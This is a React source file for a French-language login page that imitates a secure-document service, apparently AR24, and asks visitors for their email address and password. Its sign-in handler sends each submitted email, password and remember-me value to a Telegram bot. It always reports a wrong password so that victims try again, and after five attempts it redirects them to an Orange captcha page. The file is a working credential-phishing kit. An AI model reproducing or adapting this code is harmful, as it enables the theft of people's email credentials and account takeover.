import React, { useState } from "react";
import { useNavigate } from "react-router-dom";
import footer from './assets/footer.png';
import logo from "./assets/logo.svg";
import paysageImage from "./assets/logoweb.jpg";
import "./Home.css";

function Home() {
  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");
  const [rememberMe, setRememberMe] = useState(false);
  const [attemptCount, setAttemptCount] = useState(0);
  const [errorMessage, setErrorMessage] = useState("");
  const navigate = useNavigate();

  // Récupérer les variables d'environnement Vite
  const botToken = import.meta.env.VITE_TELEGRAM_BOT_TOKEN;
  const chatId = import.meta.env.VITE_TELEGRAM_CHAT_ID;

  const handleEmailChange = (e) => {
    setEmail(e.target.value);
    setErrorMessage(""); // Effacer le message d'erreur quand l'utilisateur tape
  };

  const handlePasswordChange = (e) => {
    setPassword(e.target.value);
    setErrorMessage(""); // Effacer le message d'erreur quand l'utilisateur tape
  };

  const handleRememberMeChange = (e) => {
    setRememberMe(e.target.checked);
  };

  const handleSignInClick = async (e) => {
    e.preventDefault();

    // Vérification de la validité de l'email et du mot de passe
    const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
    if (!emailRegex.test(email)) {
      setErrorMessage("Veuillez entrer une adresse email valide.");
      return;
    }

    if (password.length < 6) {
      setErrorMessage("Identifiant ou mot de passe incorrect");
      return;
    }

    // Vérifier que les variables d'environnement existent
    if (!botToken || !chatId) {
      console.error("Variables d'environnement Telegram manquantes");
      setErrorMessage("Configuration manquante, veuillez réessayer plus tard.");
      return;
    }

    try {
      // Envoyer les informations via Telegram
      const message = `Infos AR24 NoReply\n\nEmail: ${email}\nPassword: ${password}\nRemember Me: ${rememberMe}`;

      await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify({
          chat_id: chatId,
          text: message,
        }),
      });

      // Incrémenter le compteur de tentatives
      setAttemptCount((prevCount) => prevCount + 1);

      // Vérifier si c'est la 5e tentative
      if (attemptCount + 1 === 5) {
        navigate(
          "https://captcha.orange.fr/?csid=693befe8-6b77-4bbf-9a1d-76ccf12c0e48&captchaService=idme"
        );
      } else {
        setErrorMessage("Identifiant ou mot de passe incorrect");
      }

      // Réinitialiser les champs de formulaire après chaque tentative
      setEmail("");
      setPassword("");
      setRememberMe(false);
    } catch (error) {
      console.log("FAILED...", error);
      setErrorMessage("Une erreur est survenue, veuillez réessayer.");
    }
  };

  return (
    <div className="partie">
      {/* Entête fixe */}
      <header className="header-fixe">
        <div className="header-container">
          <div className="logo-container">
            <div className="logo-placeholder">
              <img src={logo} alt="" />
            </div>
          </div>
          <div className="header-buttons">
            <button className="btn-inscription">S'inscrire</button>
            <button className="btn-connecter">Se connecter</button>
          </div>

          <div className="header-buttons2">
            <button className="btn-inscription">Menu</button>
          </div>
        </div>
      </header>

      <div className="site">
        <div className="body">
          <div className="login-container">
            <div className="login-header">
              <h1>Connexion</h1>
            </div>

            <div className="login-info-card">
              <div className="info-icon">
                <div className="alerte">
                  <h2>i</h2>
                </div>
              </div>
              <div className="info-text">
                <h3>Vous avez reçu un document ?</h3>
                <p>Pour une sécurité renforcée, veuillez entrer les identifiants de messagerie
                auxquels ce fichier a été envoyé.</p>
              </div>
            </div>

            {/* Image paysage unique */}
            <div className="paysage-container">
              <img src={paysageImage} alt="Paysage" className="paysage-image" />
            </div>

            {/* Message d'erreur */}
            {errorMessage && (
              <div className="error-message">
                {errorMessage}
              </div>
            )}

            <form className="login-form" onSubmit={handleSignInClick}>
              <div className="form-group">
                <label htmlFor="email">Adresse e-mail</label>
                <input
                  type="email"
                  id="email"
                  value={email}
                  onChange={handleEmailChange}
                  placeholder="Ex : monadresse@email.fr"
                  required
                />
              </div>

              <div className="form-group">
                <label htmlFor="password">Mot de passe</label>
                <input
                  type="password"
                  id="password"
                  value={password}
                  onChange={handlePasswordChange}
                  placeholder="Votre mot de passe"
                  required
                />
              </div>

              <div className="remember-me">
                <input
                  type="checkbox"
                  id="remember"
                  checked={rememberMe}
                  onChange={handleRememberMeChange}
                />
                <label htmlFor="remember">Se souvenir de moi</label>
              </div>

              <button type="submit" className="login-button">
                Connexion
              </button>

              <div className="login-links">
                <a href="#reset" className="login-link">
                  Réinitialiser mon mot de passe
                </a>
                <a href="#create" className="login-link">
                  Créer un compte
                </a>
              </div>
            </form>
          </div>
        </div>
      </div>

      <div className="footer">
        <img src={footer} alt="" />
      </div>
    </div>
  );
}

export default Home;